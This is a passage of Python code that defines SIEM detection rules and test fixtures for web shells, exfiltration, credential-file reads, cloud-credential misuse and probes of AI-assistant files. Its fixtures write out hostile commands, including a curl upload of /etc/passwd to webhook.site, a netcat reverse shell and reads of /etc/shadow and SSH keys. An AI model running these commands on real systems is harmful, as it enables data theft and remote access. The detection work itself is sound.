             "script": [[c("TargetFilename", ["re"], r"(?i)(?:^|[\\/])(?:confirm|confirmation|checkout_confirm|config\.inc|wp-conf|cache|upload)\w*\.(?:php|phtml|jsp|aspx)$")],
                        [c("TargetFilename", ["endswith"], ".php", ".phtml", ".jsp", ".aspx")]],
             "deleted": [[c("FileOp", [], "delete")]]},
            "proc and root and script and not deleted", None,
            refs=[FSH + "cairn/sentinel/hunting/05-uploader-shells-and-skimmer-loaders-on-web-servers.kql:14-31"],
            desc="Cairn 05's third kind (a JavaScript library written by the web process) is left out: without the file content it matches every build that node or java runs under /home or /opt."),
        own("TD_SIEM_U24_CRONTAB", "crontab changed by the web server user or a web server process", "MEDIUM", "T1053.003", {"category": "process_creation"},
            {"cron": [[c("Image", ["re"], r"(?i)(?:^|[\\/])(?:crontab|bash|sh)$"), c("CommandLine", ["contains"], "crontab")]],
             "webuser": [[c("User", [], "www-data", "apache", "nginx", "jboss", "tomcat", "wildfly", "nobody")],
                         [c("ParentImage", ["re"], r"(?i)(?:^|[\\/])(?:php-fpm|php|java|httpd|apache2|nginx)$")]]},
            "cron and webuser", None, refs=[FSH + "cairn/sentinel/hunting/05-uploader-shells-and-skimmer-loaders-on-web-servers.kql:32-38"])],
        fixtures=[(["TD_SIEM_U24", "TD_SIEM_U24_WEBPROC"], [fwrite(0, "/var/www/html/uploads/confirm2.php", "/usr/sbin/php-fpm")]),
                  (["TD_SIEM_U24"], [fwrite(0, "C:\\inetpub\\wwwroot\\s1.aspx", "C:\\Windows\\System32\\cmd.exe")]),
                  ([], [fwrite(0, "C:\\inetpub\\wwwroot\\s1.aspx", "C:\\Program Files\\IIS\\Microsoft Web Deploy V3\\msdeploy.exe")]),
                  ([], [fwrite(0, "/var/www/html/uploads/confirm2.php", "/usr/sbin/php-fpm", op=23)]),  # a delete
                  (["TD_SIEM_U24_CRONTAB"], [winx(0, 1, {"Image": "/usr/bin/crontab", "CommandLine": "crontab /tmp/c", "User": "www-data",
                                                           "ParentImage": "/bin/sh"}, computer="web1", sysmon=True)]),
                  ([], [winx(0, 1, {"Image": "/usr/bin/crontab", "CommandLine": "crontab -l", "User": "alice",
                                    "ParentImage": "/bin/bash"}, computer="web1", sysmon=True)])]))

    # U25: curl, wget or netcat talking to a collection or tunnel service, a raw
    # public address, or netcat with -e/-c.
    def proc(s, image, cmd):
        return winx(s, 1, {"Image": image, "CommandLine": cmd, "ParentImage": "/bin/bash"}, computer="web1", sysmon=True)
    out.append(dict(unit="U25", ref=GSH + "14-servers-calling-webhook-and-tunnel-services.kql:7-17", anchor='"webhook.site", "oast.", "interact.sh", "ngrok", "trycloudflare.com"',
                    rules=[
        own("TD_SIEM_U25", "curl, wget or netcat to a webhook, out-of-band or tunnel service, or to a raw public address", "MEDIUM", "T1567.004",
            {"category": "process_creation"},
            {"tool": [[c("Image", ["re"], r"(?i)(?:^|[\\/])(?:curl\.exe|curl|wget|nc|ncat|nc\.exe)$")]],
             "service": [[c("CommandLine", ["contains"], "webhook.site", "oast.", "interact.sh", "ngrok", "trycloudflare.com")]],
             "raw_ip": [[c("CommandLine", ["re"], r"https?://\d{1,3}(?:\.\d{1,3}){3}")]],
             "private_ip": [[c("CommandLine", ["re"], r"https?://(?:10\.|172\.(?:1[6-9]|2\d|3[01])\.|192\.168\.)\d")]],
             "netcat_exec": [[c("Image", ["re"], r"(?i)(?:^|[\\/])(?:nc|ncat|nc\.exe)$"), c("CommandLine", ["contains"], " -e ", " -c ")]]},
            "tool and (service or (raw_ip and not private_ip) or netcat_exec)", None,
            desc="Upstream reads the first http(s) address in the command line; this port drops the line when any of its raw addresses is private.")],
        fixtures=[(["TD_SIEM_U25"], [proc(0, "/usr/bin/curl", "curl -s -d @/etc/passwd https://webhook.site/0f1e")]),
                  (["TD_SIEM_U25"], [proc(0, "/usr/bin/wget", "wget http://203.0.113.80/x.sh -O /tmp/x.sh")]),
                  (["TD_SIEM_U25"], [proc(0, "/usr/bin/nc", "nc 203.0.113.80 4444 -e /bin/sh")]),
                  ([], [proc(0, "/usr/bin/wget", "wget http://10.0.0.80/x.sh -O /tmp/x.sh")]),
                  ([], [proc(0, "/usr/bin/python3", "python3 -c 'print(1)' https://webhook.site/0f1e")])]))

    # U27: an application calling Microsoft Graph with a scripted client, 100 or more
    # requests or 20 or more denials an hour.
    graph_ls = {"product": "azure", "service": "graphactivitylogs"}
    graph_sel = {"graph": [[c("category", ["cased"], "MicrosoftGraphActivityLogs"), c("properties.servicePrincipalId", ["re"], ".")]],
                 "scripted": [[c("properties.userAgent", ["contains"], "urllib", "python-requests", "artex")],
                              [c("properties.userAgent", ["startswith"], "curl/", "azure-toolkit/")]]}
    graph_key = ["properties.appId", "properties.servicePrincipalId", "properties.userAgent"]
    def graph(i, s, status=200, ua="azure-toolkit/1.0"):
        return az(s, "MicrosoftGraphActivityLogs", operationName="Microsoft Graph Activity", resourceId="/tenants/t/providers/microsoft.graph",
                  properties={"appId": "a1", "servicePrincipalId": "sp-1", "userAgent": ua, "responseStatusCode": status,
                              "requestUri": f"https://graph.microsoft.com/v1.0/users/{i}", "ipAddress": "203.0.113.50"})
    out.append(dict(unit="U27", ref=GSH + "16-scripted-microsoft-graph-bursts-by-an-application.kql:8-18", anchor='UserAgent startswith "azure-toolkit/"',
                    rules=[
        own("TD_SIEM_U27", "Application sent 100 or more Microsoft Graph requests in an hour with a scripted client", "MEDIUM", "T1087.004", graph_ls,
            graph_sel, "graph and scripted", {"type": "event_count", "group_by": graph_key, "timespan": "1h", "gte": 100}),
        own("TD_SIEM_U27_DENIED", "Application was denied 20 or more Microsoft Graph requests in an hour with a scripted client", "MEDIUM", "T1087.004", graph_ls,
            dict(graph_sel, denied=[[c("properties.responseStatusCode", ["num"], "401", "403")]]), "graph and scripted and denied",
            {"type": "event_count", "group_by": graph_key, "timespan": "1h", "gte": 20})],
        fixtures=[(["TD_SIEM_U27"], burst(100, graph, step=30)),
                  (["TD_SIEM_U27_DENIED"], burst(20, lambda i, s: graph(i, s, status=403), step=30)),
                  ([], burst(99, graph, step=30) + [graph(99, 2970, ua="Mozilla/5.0")])]))

    # U33: card data staging and wipe in MySQL audit logs (Cairn).
    pay = r"(?i)\b(?:sales_flat_order_payment|sales_flat_quote_payment|sales_order_payment|quote_payment)\b"
    def mysql(s, sql):
        return az(s, "MySqlAuditLogs", operationName="LogEvent",
                  resourceId="/SUBSCRIPTIONS/S/RESOURCEGROUPS/RG/PROVIDERS/MICROSOFT.DBFORMYSQL/FLEXIBLESERVERS/SHOPDB",
                  properties={"event_class": "general_log", "event_subclass": "LOG", "user": "shop", "host": "10.0.0.5", "sql_text": sql})
    out.append(dict(unit="U33", ref=FSH + "cairn/sentinel/hunting/06-card-data-staging-and-wipe-in-databases.kql:13-26", anchor='Sql has "cc_number_enc"',
                    rules=[
        own("TD_SIEM_U33", "Card data staging or wipe in a MySQL audit log: ZQ staging tables, backup table drops, encrypted card column reads, payment table updates or selects",
            "MEDIUM", "T1213", {"product": "azure", "service": "mysqlauditlogs"},
            {"mysql": [[c("category", ["cased"], "MySqlAuditLogs", "MySqlSlowLogs")]],
             "zq": [[c("properties.sql_text", ["re"], r"(?i)\b(create|drop)\s+table\s+(if\s+(not\s+)?exists\s+)?`?zq")]],
             "drop_backup": [[c("properties.sql_text", ["re"], r"(?i)\bdrop\s+table\b"), c("properties.sql_text", ["re"], r"(?i)(zq|backup)")]],
             "card_column": [[c("properties.sql_text", ["re"], r"(?i)\bcc_number_enc\b")]],
             "payment_update": [[c("properties.sql_text", ["re"], r"(?i)\bupdate\b"), c("properties.sql_text", ["re"], pay)]],
             "payment_select": [[c("properties.sql_text", ["re"], r"(?i)\b(select|into\s+outfile)\b"), c("properties.sql_text", ["re"], pay),
                                 c("properties.sql_text", ["re"], r"(?i)(additional_information|additional_data|cc_)")]]},
            "mysql and (zq or drop_backup or card_column or payment_update or payment_select)", None)],
        fixtures=[(["TD_SIEM_U33"], [mysql(0, "SELECT entity_id, cc_number_enc FROM sales_flat_order_payment")]),
                  (["TD_SIEM_U33"], [mysql(0, "CREATE TABLE `zq_orders` AS SELECT * FROM sales_flat_order")]),
                  (["TD_SIEM_U33"], [mysql(0, "UPDATE sales_flat_quote_payment SET additional_information = NULL")]),
                  ([], [mysql(0, "SELECT entity_id, method FROM sales_flat_order_payment_audit")]),
                  ([], [mysql(0, "UPDATE catalog_product SET price = 1")])]))

    # U10: EC2 instance-role credentials (session named after the instance) used
    # from two or more outside addresses for secret, parameter, command or
    # discovery calls.
    role_arn = "arn:aws:sts::111122223333:assumed-role/web-role/i-0a1b2c3d4e5f60718"
    def rolecall(i, s, ip, name="GetSecretValue", arn=role_arn):
        return ct(s, name, ip=ip, arn=arn, typ="AssumedRole", source="secretsmanager.amazonaws.com")
    out.append(dict(unit="U10", ref=BSH + "08-aws-credentials-used-at-machine-speed.kql:40-49", anchor='UserIdentityArn matches regex @"/i-[0-9a-f]{8,17}$"', rules=[
        own("TD_SIEM_U10", "EC2 instance-role credentials used from two or more outside addresses", "HIGH", "T1078.004", ct_ls,
            {"call": [[c("userIdentity.type", ["cased"], "AssumedRole"), c("userIdentity.arn", ["re"], r"/i-[0-9a-f]{8,17}$"),
                       c("sourceIPAddress", ["re"], PUBLIC_IP4),
                       c("eventName", ["cased"], "GetSecretValue", "GetSessionToken", "GetParameter", "GetParameters", "SendCommand",
                         "DescribeInstanceAttribute", "GetCallerIdentity")]], "private": priv}, "call and not private",
            {"type": "value_count", "group_by": ["userIdentity.arn"], "field": "sourceIPAddress", "timespan": "30d", "gte": 2},
            desc="Upstream counts the role's addresses over all of its calls and then lists these calls; this port counts the addresses of these calls only (a subset).")],
        fixtures=[(["TD_SIEM_U10"], [rolecall(0, 0, "198.51.100.4"), rolecall(1, 3600, "203.0.113.77")]),
                  ([], [rolecall(0, 0, "198.51.100.4"), rolecall(1, 3600, "198.51.100.4")]),
                  ([], [rolecall(0, 0, "198.51.100.4"), rolecall(1, 3600, "10.0.0.77")]),
                  ([], [rolecall(0, 0, "198.51.100.4"), rolecall(1, 31 * 86400, "203.0.113.77")])]))  # second address after 30 days

    # U02: proxy traffic to a model API or model gateway.
    china = ["api.deepseek.com", "dashscope.aliyuncs.com", "dashscope-intl.aliyuncs.com", "dashscope-us.aliyuncs.com", "open.bigmodel.cn", "api.z.ai",
             "api.moonshot.cn", "api.moonshot.ai", "api.kimi.com", "code.kimi.com", "api.kimi.ai", "api.minimax.io", "api.minimax.cn", "api.minimaxi.com",
             "ark.cn-beijing.volces.com", "api.siliconflow.cn", "api.siliconflow.com", "api.stepfun.com", "api.stepfun.ai", "tokenhub.tencentmaas.com",
             "api.lkeap.cloud.tencent.com", "api.hunyuan.cloud.tencent.com", "qianfan.baidubce.com", "api.xiaomimimo.com", "api-inference.modelscope.cn"]
    gateways = ["openrouter.ai", "api.novita.ai", "zenmux.ai", "api.ofox.ai", "api.together.xyz", "api.groq.com", "api.tensorx.ai"]
    western = ["api.openai.com", "api.anthropic.com", "generativelanguage.googleapis.com", "api.mistral.ai", "api.x.ai"]
    def host_re(hosts):  # Kusto has: the host as whole tokens
        return r"(?i)(?:^|[^a-z0-9])(?:" + "|".join(re.escape(h) for h in hosts) + r")(?:[^a-z0-9]|$)"
    def squid(s, host, ip="10.0.0.9"):
        return {"fmt": "squid", "file": "access.log", "line": f"{SIEM_T0 + s:.3f}    120 {ip} TCP_TUNNEL/200 512 CONNECT {host}:443 - HIER_DIRECT/203.0.113.30 -"}
    out.append(dict(unit="U02", ref=BSH + "02-ai-model-api-traffic-from-servers.kql:14-30", anchor='let Western = dynamic(["api.openai.com"', rules=[
        own("TD_SIEM_U02_CHINA", "Proxy traffic to a Chinese model API", "LOW", "T1588.007", {"category": "proxy"},
            {"host": [[c("cs-host", ["re"], host_re(china))]]}, "host", None),
        own("TD_SIEM_U02_GATEWAY", "Proxy traffic to a model gateway", "LOW", "T1588.007", {"category": "proxy"},
            {"host": [[c("cs-host", ["re"], host_re(gateways))]]}, "host", None),
        own("TD_SIEM_U02_WESTERN", "Proxy traffic to a Western model API", "INFO", "T1588.007", {"category": "proxy"},
            {"host": [[c("cs-host", ["re"], host_re(western))]]}, "host", None,
            desc="A lead only from a server, container host or build agent: exclude developer subnets and approved AI gateways.")],
        fixtures=[(["TD_SIEM_U02_CHINA"], [squid(0, "api.deepseek.com")]), (["TD_SIEM_U02_GATEWAY"], [squid(0, "openrouter.ai")]),
                  (["TD_SIEM_U02_WESTERN"], [squid(0, "api.anthropic.com")]), ([], [squid(0, "api.deepseeker.com"), squid(1, "notopenrouter.ai")])]))

    # U13: an assistant credential or MCP file requested from a web server; or one
    # client asking for three or more different MCP, assistant or model paths.
    files = ["/.claude/.credentials.json", "/.config/claude/.credentials.json", "/.claude/settings.json", "/.claude/settings.local.json",
             "/.claude/mcp.json", "/.mcp.json", "/.cursor/mcp.json", "/.cursor/mcp_config.json", "/.vscode/mcp.json", "/.mcp/config.json"]
    kinds = [[c("cs-uri-stem", [], *files)], [c("cs-method", [], "POST"), c("cs-uri-stem", [], "/mcp", "/api/mcp", "/messages", "/message")],
             [c("cs-uri-stem", [], "/sse", "/mcp/sse")], [c("cs-method", [], "GET"), c("cs-uri-stem", [], "/v1/models", "/api/tags")]]
    out.append(dict(unit="U13", ref=BSH + "10-probes-for-ai-assistant-files-mcp-servers-and-model-endpoints.kql:17-45",
                    anchor='where set_has_element(Kinds, "assistant file") or DifferentPaths >= 3',
                    kql=[("behaviors/hunting/10-probes-for-ai-assistant-files-mcp-servers-and-model-endpoints.jsonl", ["TD_SIEM_U13_FILE", "TD_SIEM_U13"],
                          {"a credential file request before the hunt's window": "relative to the query's 14-day lookback from now; an offline hunt judges the evidence it is given"})],
                    rules=[
        own("TD_SIEM_U13_FILE", "Web request for an AI coding assistant credential or MCP configuration file", "MEDIUM", "T1552.001", {"category": "webserver"},
            {"file": kinds[:1]}, "file", None),
        own("TD_SIEM_U13", "One client asked for three or more different MCP, assistant or model paths", "LOW", "T1595.003", {"category": "webserver"},
            {"probe": kinds}, "probe", {"type": "value_count", "group_by": ["c-ip"], "field": "cs-uri-stem", "timespan": "14d", "gte": 3},
            desc="Grouped by client address only: a combined access log names no site.")],
        fixtures=[(["TD_SIEM_U13_FILE"], [web(0, "203.0.113.7", "/.claude/.credentials.json", status=404)]),
                  (["TD_SIEM_U13"], [web(0, "203.0.113.7", "/mcp", method="POST"), web(1, "203.0.113.7", "/sse"), web(2, "203.0.113.7", "/v1/models")]),
                  ([], [web(0, "203.0.113.7", "/mcp", method="GET"), web(1, "203.0.113.7", "/sse"), web(2, "203.0.113.7", "/v1/models")])]))

    # U15: an outside client asks for three or more configuration or backup paths and
    # at least one is served (analytics config-backup-file-served).
    backup = r"(?i)(/\.git/(HEAD|config)|/\.env(\.bak|\.old|\.backup|\.local)?$|/\.svn/|backup\.(zip|tar|tar\.gz|sql)|db_back|database\.sql|dump\.sql|wp-config\.php\.(bak|old|save))"
    bk = {"path": [[c("cs-uri-stem", ["re"], backup)]], "private": [[c("c-ip", ["cidr"], *PRIVATE4)]]}
    out.append(dict(unit="U15", ref="general/sentinel/analytics/config-backup-file-served.yaml:20-25", anchor="where Served > 0 and Paths >= 3", rules=[
        own("TD_SIEM_U15_PATHS", "Outside client asked for three or more configuration or backup paths in an hour", "LOW", "T1595.003", {"category": "webserver"},
            bk, "path and not private", {"type": "value_count", "group_by": ["c-ip"], "field": "cs-uri-stem", "timespan": "1h", "gte": 3}),
        own("TD_SIEM_U15_SERVED", "Configuration or backup file served (200 or 206) to an outside client", "MEDIUM", "T1552.001", {"category": "webserver"},
            dict(bk, served=[[c("sc-status", ["num"], "200", "206")]]), "path and served and not private", None),
        dict(id="TD_SIEM_U15", title="Configuration or backup files swept and served to one outside client", sev="HIGH", attack="T1552.001",
             desc="Grouped by client address only: a combined access log names no site.",
             corr={"type": "temporal", "rules": ["TD_SIEM_U15_PATHS", "TD_SIEM_U15_SERVED"], "group_by": ["c-ip"], "timespan": "1h"})],
        fixtures=[(["TD_SIEM_U15", "TD_SIEM_U15_PATHS", "TD_SIEM_U15_SERVED"],
                   [web(0, "203.0.113.7", "/.git/HEAD", 404), web(10, "203.0.113.7", "/backup.zip", 404), web(20, "203.0.113.7", "/.env.bak", 200)]),
                  (["TD_SIEM_U15_PATHS"], [web(0, "203.0.113.7", "/.git/HEAD", 404), web(10, "203.0.113.7", "/backup.zip", 404), web(20, "203.0.113.7", "/.env.bak", 403)]),
                  ([], [web(0, "10.0.0.7", "/.git/HEAD", 200), web(10, "10.0.0.7", "/backup.zip", 404), web(20, "10.0.0.7", "/.env.bak", 404)])]))

    # U32: one client asks for >= 100 different paths with >= 50 client errors in a minute.
    def sweep(i, s, ip="203.0.113.7", status=404):
        return web(s, ip, f"/p{i:03d}", status=status if i % 2 else 200, ua="Fuzz Faster U Fool v2.1.0")
    out.append(dict(unit="U32", ref=GSH + "21-one-client-sweeping-many-paths-in-a-minute.kql:13-26", anchor="let MinClientErrors = 50;",
                    kql=[("general/hunting/21-one-client-sweeping-many-paths-in-a-minute.jsonl", ["TD_SIEM_U32"])], rules=[
        own("TD_SIEM_U32_PATHS", "One client asked for 100 or more different paths in a minute", "LOW", "T1595.003", {"category": "webserver"},
            {"req": [[c("c-ip", ["re"], ".")]]}, "req", {"type": "value_count", "group_by": ["c-ip"], "field": "cs-uri-stem", "timespan": "1m", "gte": 100}),
        own("TD_SIEM_U32_ERRORS", "One client got 50 or more client errors (4xx) in a minute", "LOW", "T1595.003", {"category": "webserver"},
            {"err": [[c("c-ip", ["re"], "."), c("sc-status", ["re"], "^4")]]}, "err",
            {"type": "event_count", "group_by": ["c-ip"], "timespan": "1m", "gte": 50}),
        dict(id="TD_SIEM_U32", title="One client swept 100 or more paths with 50 or more client errors in a minute", sev="MEDIUM", attack="T1595.003",
             desc="Grouped by client address only: a combined access log names no site.",
             corr={"type": "temporal", "rules": ["TD_SIEM_U32_PATHS", "TD_SIEM_U32_ERRORS"], "group_by": ["c-ip"], "timespan": "1m"})],
        fixtures=[(["TD_SIEM_U32", "TD_SIEM_U32_PATHS", "TD_SIEM_U32_ERRORS"], burst(100, sweep, step=0.5)),
                  (["TD_SIEM_U32_PATHS"], burst(100, lambda i, s: sweep(i, s, status=200), step=0.5)),
                  ([], burst(99, sweep, step=0.5))]))

    # U43: the same page fetched twice within two seconds by one client, for five
    # or more pages in an hour (PentAGI's scraper).
    static = r"(?i)\.(js|css|png|jpe?g|gif|svg|ico|woff2?|ttf|map|webp)(\?|$)"
    def page(s, n, ip="203.0.113.7"):
        return web(s, ip, f"/docs/page{n}?v=1", ua="Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/120.0")
    pairs = lambda gap: [x for n in range(5) for x in (page(n * 60, n), page(n * 60 + gap, n))]
    out.append(dict(unit="U43", ref=FSH + "pentagi/sentinel/hunting/04-every-page-fetched-twice-at-once.kql:13-27", anchor="| where Hits == 2", rules=[
        own("TD_SIEM_U43_PAIR", "Same page fetched twice within two seconds by one client", "INFO", "T1594", {"category": "webserver"},
            {"get": [[c("cs-method", ["cased"], "GET"), c("c-ip", ["re"], ".")]], "static": [[c("cs-uri", ["re"], static)]]}, "get and not static",
            {"type": "event_count", "group_by": ["c-ip", "cs-uri"], "timespan": "2s", "gte": 2},
            desc="Upstream keeps a 2-second bin with exactly two hits; this port fires on the second hit inside 2 seconds."),
        dict(id="TD_SIEM_U43", title="Five or more pages each fetched twice at once by one client in an hour (PentAGI scraper)", sev="MEDIUM", attack="T1594",
             desc="Grouped by client address only: a combined access log names no site.",
             corr={"type": "value_count", "rules": ["TD_SIEM_U43_PAIR"], "group_by": ["c-ip"], "field": "cs-uri", "timespan": "1h", "gte": 5})],
        fixtures=[(["TD_SIEM_U43", "TD_SIEM_U43_PAIR"], pairs(1)),
                  ([], pairs(3)),  # second fetch outside 2 seconds
                  (["TD_SIEM_U43_PAIR"], pairs(1)[:8]),
                  (["TD_SIEM_U43_PAIR"], [x for n in range(5) for x in (page(n * 1000, n), page(n * 1000 + 1, n))])]))  # five pairs over 67 minutes

    # U19: one address signing in as three or more service principals.
    def spsign(i, s, ip="203.0.113.50"):
        return az(s, "ServicePrincipalSignInLogs", operationName="Sign-in activity", resourceId="/tenants/t/providers/Microsoft.aadiam",
                  resultType="0", callerIpAddress=ip, properties={"appId": f"app-{i}", "servicePrincipalId": f"sp-{i}", "servicePrincipalName": f"App {i}",
                                                                   "resourceDisplayName": "Microsoft Graph", "ipAddress": ip, "status": {"errorCode": 0}})
    out.append(dict(unit="U19", ref=GSH + "07-service-principal-secret-failures-then-success.kql:10-16", anchor="or ServicePrincipals >= 3", rules=[
        own("TD_SIEM_U19", "One address signed in as three or more service principals", "MEDIUM", "T1078.004", {"product": "azure", "service": "signinlogs"},
            {"sp": [[c("category", ["cased"], "ServicePrincipalSignInLogs"), c("properties.servicePrincipalId", ["re"], ".")]]}, "sp",
            {"type": "value_count", "group_by": ["IPAddress"], "field": "properties.servicePrincipalId", "timespan": "14d", "gte": 3},
            desc="The hunt's other branch (secret failures 7000215/7000222 and a success from one address) is not ported: see the inventory.")],
        fixtures=[(["TD_SIEM_U19"], burst(3, spsign, step=60)),
                  ([], burst(2, spsign, step=60) + [spsign(2, 120, ip="203.0.113.51")])]))
    # U30: one account's commands name three or more kinds of secret file in 10 minutes.
    env_tail = not_words(["example", "sample", "template", "dist"])
    secret_kinds = [
        ("SHADOW", "the password file", [[c("CommandLine", ["contains"], "/etc/shadow")]]),
        ("ENV", "an env file", [[c("CommandLine", ["re"], r"""(^|[\s/\\'"=])\.env(\.""" + env_tail + r""")?([\s'";|&)]|$)""")]]),
        ("SSHKEY", "an SSH private key", [[c("CommandLine", ["re"], r"id_(rsa|ecdsa|ed25519)([^.\w]|$)")]]),
        ("AWS", "AWS credentials", [[c("CommandLine", ["contains"], ".aws/credentials")]]),
        ("AZURE", "the Azure CLI folder", [[c("CommandLine", ["contains"], ".azure/")]]),
        ("KUBE", "a Kubernetes config", [[c("CommandLine", ["contains"], ".kube/config")]]),
        ("GIT", "Git credentials", [[c("CommandLine", ["contains"], ".git-credentials")]]),
        ("DB", "a database client file", [[c("CommandLine", ["contains"], ".pgpass", ".my.cnf")]]),
        ("APPCONFIG", "an application configuration file", [[c("CommandLine", ["contains"], "wp-config.php", "web.config", "appsettings.json")]]),
    ]
    acct = ["Computer", "User"]
    def cmd(s, line, user="www-data"):
        return winx(s, 1, {"Image": "/usr/bin/cat", "CommandLine": line, "User": user, "ParentImage": "/bin/bash"}, computer="web1", sysmon=True)
    u30 = [own(f"TD_SIEM_U30_{k}", f"Command names {what}", "INFO", "T1552.001", {"category": "process_creation"}, {"kind": sel}, "kind", None,
               desc="One kind of the U30 count; alone it is context.") for k, what, sel in secret_kinds]
    u30.append(dict(id="TD_SIEM_U30", title="One account's commands read three or more kinds of secret file in 10 minutes", sev="HIGH", attack="T1552.001",
                    desc="Grouped by host (Computer) and account (User), the fields Sysmon records carry.",
                    corr={"type": "value_count", "rules": [r["id"] for r in u30], "group_by": acct, "field": "_rule", "timespan": "10m", "gte": 3}))
    out.append(dict(unit="U30", ref=GSH + "19-commands-reading-several-kinds-of-secret-files.kql:14-37", anchor="let MinKinds = 3;", rules=u30,
                    kql=[("general/hunting/19-commands-reading-several-kinds-of-secret-files.jsonl", ["TD_SIEM_U30"])], fixtures=[
        (["TD_SIEM_U30", "TD_SIEM_U30_SHADOW", "TD_SIEM_U30_ENV", "TD_SIEM_U30_SSHKEY"],
         [cmd(0, "cat /etc/shadow"), cmd(60, "cat /var/www/app/.env"), cmd(120, "cat /home/deploy/.ssh/id_rsa")]),
        (["TD_SIEM_U30_SHADOW", "TD_SIEM_U30_SSHKEY"], [cmd(0, "cat /etc/shadow"), cmd(60, "cat /var/www/app/.env.example"), cmd(120, "cat /home/deploy/.ssh/id_rsa.pub"),
                                                         cmd(180, "cat /root/.ssh/id_ed25519")]),
        (["TD_SIEM_U30_AWS", "TD_SIEM_U30_AZURE", "TD_SIEM_U30_KUBE"],
         [cmd(0, "cat /root/.aws/credentials"), cmd(60, "ls /root/.azure/"), cmd(120, "cat /root/.kube/config", user="root")]),
        (["TD_SIEM_U30_GIT", "TD_SIEM_U30_DB", "TD_SIEM_U30_APPCONFIG"],
         [cmd(0, "cat /root/.git-credentials"), cmd(60, "cat /root/.pgpass"), cmd(700, "cat /var/www/wp-config.php")])]))

    # U31: short-lived web shells with numbered names: script files in a web folder
    # each created and deleted within 10 minutes, three or more per folder.
    web_folder = c("TargetFilename", ["contains"], "\\inetpub\\", "\\webapps\\", "\\htdocs\\", "/var/www/", "/webapps/", "/usr/share/nginx/",
                   "/srv/www/", "/public_html/")
    # One run of digits in the name (s1.php, t_001.aspx): upstream groups names by
    # their digit pattern, which a single field rule cannot do; one run keeps out
    # hashed names (compiled view caches), which upstream's grouping leaves alone.
    numbered = c("TargetFilename", ["re"], r"(?i)[\\/][^\\/\d]*\d+[^\\/\d]*\.(php|phtml|jsp|jspx|asp|aspx|ashx|asmx)$")
    def shell(s, n, op=11, folder="C:\\inetpub\\wwwroot\\up\\"):
        return winx(s, op, {"Image": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "TargetFilename": f"{folder}s{n}.aspx"}, computer="web1", sysmon=True)
    out.append(dict(unit="U31", ref=GSH + "20-short-lived-web-shells-with-numbered-names.kql:14-33", anchor="let MaxLifetime = 10m;",
                    kql=[("general/hunting/20-short-lived-web-shells-with-numbered-names.jsonl", ["TD_SIEM_U31"])], rules=[
        own("TD_SIEM_U31_CREATE", "Numbered script file created in a web folder", "INFO", "T1505.003", fe,
            {"script": [[web_folder, numbered, c("FileOp", [], "create", "rename")]]}, "script", None,
            desc="One step of TD_SIEM_U31; alone it is context."),
        own("TD_SIEM_U31_DELETE", "Numbered script file deleted from a web folder", "INFO", "T1070.004", fe,
            {"script": [[web_folder, numbered, c("FileOp", [], "delete")]]}, "script", None, desc="One step of TD_SIEM_U31; alone it is context."),
        dict(id="TD_SIEM_U31_SHORTLIVED", title="Script file in a web folder created and deleted again within 10 minutes", sev="LOW", attack="T1505.003",
             corr={"type": "temporal_ordered", "rules": ["TD_SIEM_U31_CREATE", "TD_SIEM_U31_DELETE"], "group_by": ["Computer", "TargetFilename"], "timespan": "10m"}),
        dict(id="TD_SIEM_U31", title="Three or more short-lived numbered scripts in one web folder", sev="HIGH", attack="T1505.003",
             desc="Grouped by folder; upstream also groups by the name with its digits replaced, so s1.php, s2.php and a1.php count together here.",
             corr={"type": "value_count", "rules": ["TD_SIEM_U31_SHORTLIVED"], "group_by": ["Computer", "TargetDirectory"], "field": "TargetFilename",
                   "timespan": "30d", "gte": 3})],
        fixtures=[(["TD_SIEM_U31", "TD_SIEM_U31_SHORTLIVED", "TD_SIEM_U31_CREATE", "TD_SIEM_U31_DELETE"],
                   [x for n in range(3) for x in (shell(n * 120, n), shell(n * 120 + 30, n, op=23))]),
                  (["TD_SIEM_U31_CREATE", "TD_SIEM_U31_DELETE"], [x for n in range(3) for x in (shell(n * 120, n), shell(n * 120 + 700, n, op=23))]),
                  (["TD_SIEM_U31_SHORTLIVED", "TD_SIEM_U31_CREATE", "TD_SIEM_U31_DELETE"],
                   [x for n in range(3) for x in (shell(n * 120, n, folder=f"C:\\inetpub\\wwwroot\\d{n}\\"), shell(n * 120 + 30, n, op=23, folder=f"C:\\inetpub\\wwwroot\\d{n}\\"))]),
                  ([], [winx(0, 11, {"Image": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "TargetFilename": "C:\\inetpub\\wwwroot\\up\\shell.aspx"}, computer="web1", sysmon=True),
                        winx(30, 23, {"Image": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "TargetFilename": "C:\\inetpub\\wwwroot\\up\\shell.aspx"}, computer="web1", sysmon=True)])]))

    # U40: hunt 31 unions three signals with no join between them (the w3wp shell,
    # the w3wp file writes, the AWS burst), so each is its own rule; the burst needs
    # >= 100 List/Get/Describe calls across >= 8 services from one address in 30 minutes.
    aws_enum = {"enum": [[c("userAgent", ["contains"], "Boto3/", "Botocore/", "aws-sdk-go", "aws-cli/"), c("eventName", ["startswith"], "List", "Get", "Describe")],
                         [c("userAgent", ["contains"], "Boto3/", "Botocore/", "aws-sdk-go", "aws-cli/"), c("eventName", ["cased"], "HeadObject", "CopyObject", "DeleteObject")]]}
    services = ["s3", "iam", "ec2", "lambda", "rds", "secretsmanager", "ssm", "sts", "kms", "dynamodb"]
    def enum(i, s, nsvc=8, ip="47.79.4.33"):
        return ct(s, ["ListBuckets", "GetUser", "DescribeInstances", "ListFunctions", "DescribeDBInstances", "GetSecretValue", "GetParameter",
                      "GetCallerIdentity", "ListKeys", "ListTables"][i % nsvc], ip=ip, source=f"{services[i % nsvc]}.amazonaws.com",
                  ua="Boto3/1.40.0 md/Botocore#1.43.125", error="AccessDenied" if i % 3 else None)
    def w3wp(s, image, line):
        return winx(s, 1, {"Image": image, "CommandLine": line, "ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe"}, computer="web1", sysmon=True)
    ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    cfg = "powershell -c [System.Web.Configuration.WebConfigurationManager]::ConnectionStrings"
    w3wp_child = [c("ParentImage", ["re"], r"(?i)(?:^|[\\/])w3wp\.exe$"),
                  c("Image", ["re"], r"(?i)(?:^|[\\/])(?:cmd|powershell|pwsh|where|whoami|icacls|7z|rar|tar|certutil)\.exe$")]
    config_read = [[c("CommandLine", ["contains"], "WebConfigurationManager", "WebConfigurationFileMap", "VirtualDirectoryMapping", "ConnectionStrings", "AppSettings")]]
